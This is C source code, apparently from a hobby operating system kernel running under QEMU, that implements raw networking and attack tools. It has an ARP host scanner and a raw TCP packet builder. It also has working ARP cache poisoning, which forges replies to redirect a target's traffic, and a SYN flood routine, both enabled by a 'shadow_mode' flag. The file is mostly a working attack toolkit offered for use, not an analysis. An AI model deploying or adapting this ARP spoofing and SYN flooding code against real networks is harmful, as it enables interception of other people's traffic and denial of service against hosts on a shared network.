/* scan arp */
int scan_arp(uint32_t base_ip, int *found_count) {
    if (!net_present()) return -1;
    int found = 0;
    uint32_t net = base_ip & 0x00FFFFFFu;
    /* scan common QEMU/user-net hosts first, then a few */
    int list[6] = {1,2,3,4,15,254};
    scan_reset_arp();
    for (int k = 0; k < 6; k++) {
        uint32_t ipu = net | ((uint32_t)list[k] << 24);
        uint8_t mac[6];
        if (net_arp_resolve(ipu, mac, 2) == 0) {
            found++;
            scan_record_arp(ipu, mac);
        }
    }
    if (found_count) *found_count = found;
    return found;
}

/* tcp send payload segment with given flags */
int tcp_send_seg(uint32_t dst_ip, uint16_t dst_port, uint16_t src_port,
                        uint32_t seq, uint8_t flags, const void *data, size_t len) {
    uint8_t pkt[320];
    if (len > 280) len = 280;
    for (size_t i = 0; i < 20 + len; i++) pkt[i] = 0;
    pkt[0] = (uint8_t)(src_port >> 8); pkt[1] = (uint8_t)(src_port & 0xFF);
    pkt[2] = (uint8_t)(dst_port >> 8); pkt[3] = (uint8_t)(dst_port & 0xFF);
    pkt[4]=(uint8_t)(seq>>24); pkt[5]=(uint8_t)(seq>>16); pkt[6]=(uint8_t)(seq>>8); pkt[7]=(uint8_t)(seq);
    pkt[12] = (5 << 4);
    pkt[13] = flags;
    pkt[14] = 0xFF; pkt[15] = 0xFF;
    if (data && len > 0) {
        const uint8_t *d = (const uint8_t *)data;
        for (size_t i = 0; i < len; i++) pkt[20 + i] = d[i];
    }
    uint8_t srcip[4], dstip[4];
    {
        const char *s = net_ip_str();
        uint32_t parts[4] = {0,0,0,0}; int pi = 0;
        for (int i = 0; s[i] && pi < 4; i++) {
            if (s[i] >= '0' && s[i] <= '9') parts[pi] = parts[pi]*10 + (uint32_t)(s[i]-'0');
            else if (s[i] == '.') pi++;
            else break;
        }
        srcip[0]=(uint8_t)parts[0]; srcip[1]=(uint8_t)parts[1]; srcip[2]=(uint8_t)parts[2]; srcip[3]=(uint8_t)parts[3];
    }
    dstip[0]=(uint8_t)(dst_ip&0xFF); dstip[1]=(uint8_t)((dst_ip>>8)&0xFF);
    dstip[2]=(uint8_t)((dst_ip>>16)&0xFF); dstip[3]=(uint8_t)((dst_ip>>24)&0xFF);
    uint16_t csum = tcp_checksum(srcip, dstip, pkt, 20 + len);
    pkt[16]=(uint8_t)(csum>>8); pkt[17]=(uint8_t)(csum&0xFF);
    return net_raw_ip_send(dst_ip, 6, pkt, 20 + len);
}

/* tcp connect client */
static int tcp_got_response = 0;
int tcp_last_got_response(void) { return tcp_got_response; }
int tcp_connect(uint32_t ip, uint16_t port, const void *data, size_t len, int *rtt_ticks) {
    if (!net_present()) return -1;
    tcp_got_response = 0;
    uint64_t t0 = pit_ticks();
    uint16_t sp = 50000;
    uint32_t c0 = tcp_rx_seq;
    tcp_send_syn(ip, port, sp, 2000);
    /* wait syn-ack (bounded) */
    int ok = 0;
    for (int spin = 0; spin < 400000; spin++) {
        net_poll();
        if (tcp_rx_seq != c0 && last_tcp_dst_port == sp) {
            if (last_tcp_flags & 0x12) { ok = 1; break; }
            if (last_tcp_flags & 0x04) break; /* RST: refused */
        }
        __asm__ volatile("pause");
    }
    if (rtt_ticks) *rtt_ticks = (int)(pit_ticks() - t0);
    if (!ok) return -1;
    if (data && len > 0) {
        uint32_t c1 = tcp_rx_seq;
        tcp_send_seg(ip, port, sp, 2001, 0x18, data, len);
        for (int spin = 0; spin < 200000; spin++) {
            net_poll();
            if (tcp_rx_seq != c1) { tcp_got_response = 1; break; }
            __asm__ volatile("pause");
        }
    }
    return 0;
}

/* arp poison */
static int poison_active = 0;
static uint32_t poison_target = 0;
static uint32_t poison_spoofed = 0;
int arp_poison(uint32_t target_ip, uint32_t spoofed_ip, int count) {
    if (!shadow_mode) return -1;
    if (!net_present()) return -1;
    poison_active = 1;
    poison_target = target_ip;
    poison_spoofed = spoofed_ip;
    /* send count arp replies */
    for (int i = 0; i < count && poison_active; i++) {
        uint8_t tmac[6];
        uint8_t tip[4] = { (uint8_t)(target_ip&0xFF),(uint8_t)((target_ip>>8)&0xFF),(uint8_t)((target_ip>>16)&0xFF),(uint8_t)((target_ip>>24)&0xFF) };
        if (net_arp_resolve(target_ip, tmac, 60) != 0) {
            /* broadcast */
            for (int k=0;k<6;k++) tmac[k]=0xFF;
        }
        /* build arp reply claiming spoofed_ip is at our mac */
        struct arp_pkt a;
        a.htype = htons(1); a.ptype = htons(0x0800); a.hlen=6; a.plen=4; a.oper = htons(2);
        memcpy_u8(a.sha, e1000_mac(), 6);
        uint8_t sip[4] = { (uint8_t)(spoofed_ip&0xFF),(uint8_t)((spoofed_ip>>8)&0xFF),(uint8_t)((spoofed_ip>>16)&0xFF),(uint8_t)((spoofed_ip>>24)&0xFF) };
        memcpy_u8(a.spa, sip, 4);
        memcpy_u8(a.tha, tmac, 6);
        memcpy_u8(a.tpa, tip, 4);
        uint8_t bcast[6]={0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        eth_send(tmac[0]==0xFF?bcast:tmac, ETH_TYPE_ARP, &a, sizeof(a));
        /* delay (bounded spin: timer IRQs may be slow or missing under QEMU TCG) */
        uint64_t s = pit_ticks();
        for (int d = 0; d < 300000 && (int)(pit_ticks()-s) < 200; d++) { net_poll(); __asm__ volatile("pause"); }
    }
    poison_active = 0;
    return 0;
}
void arp_poison_stop(void) { poison_active = 0; }
int arp_poison_active(void) { return poison_active; }

/* syn flood */
static int flood_active = 0;
int syn_flood(uint32_t ip, uint16_t port, int count) {
    if (!shadow_mode) return -1;
    if (!net_present()) return -1;
    flood_active = 1;
    int sent = 0;
    for (int i = 0; i < count && flood_active; i++) {
        tcp_send_syn(ip, port, (uint16_t)(30000 + (i % 1000)), 5000 + i);
        sent++;
        if (i % 50 == 0) {
            uint64_t s = pit_ticks();
            for (int d = 0; d < 30000 && (int)(pit_ticks()-s) < 20; d++) { __asm__ volatile("pause"); }
        }
    }
    flood_active = 0;
    return sent;
}
void syn_flood_stop(void) { flood_active = 0; }
int syn_flood_active(void) { return flood_active; }

